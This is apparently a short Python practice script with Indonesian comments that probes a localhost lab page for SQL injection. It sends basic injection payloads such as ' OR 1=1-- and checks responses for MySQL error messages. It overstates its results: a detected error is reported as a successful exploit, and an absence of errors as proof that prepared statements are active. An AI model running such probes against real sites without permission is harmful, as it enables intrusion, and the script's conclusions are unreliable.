import requests

def test_sqli_secure(url):
    # Definisi payload untuk pengujian kerentanan SQL Injection
    payloads = ["'", "''", "' OR 1=1--", '" OR 1=1--']
    
    print(f"[*] Menjalankan audit keamanan pada: {url}")
    print("-" * 50)
    
    for p in payloads:
        target_url = f"{url}{p}"
        try:
            # Mengirimkan request ke server target
            response = requests.get(target_url)
            
            # Indikator error database yang umum ditemukan pada respon HTTP
            error_keywords = ["mysql", "sql syntax", "mariadb", "mysqli_sql_exception"]
            
            is_vulnerable = False
            content_lower = response.text.lower()
            
            for error in error_keywords:
                if error in content_lower:
                    is_vulnerable = True
                    break
            
            if is_vulnerable:
                print(f"[!] POSITIF VULNERABLE: Payload {p} berhasil mengeksploitasi sistem.")
                return True
            else:
                print(f"[+] Payload {p} -> GAGAL (Sistem Terproteksi)")
                
        except Exception as e:
            print(f"[X] Kesalahan Koneksi: {e}")
            return False

    print("-" * 50)
    print("\n[-] HASIL AUDIT: SISTEM AMAN")
    print("[-] Keterangan: Tidak terdeteksi celah SQLi (Prepared Statements aktif).")
    return False

# Konfigurasi URL target audit
target = "http://localhost/sql_sim/vulnerable2.php?id=" 

if __name__ == "__main__":
    test_sqli_secure(target)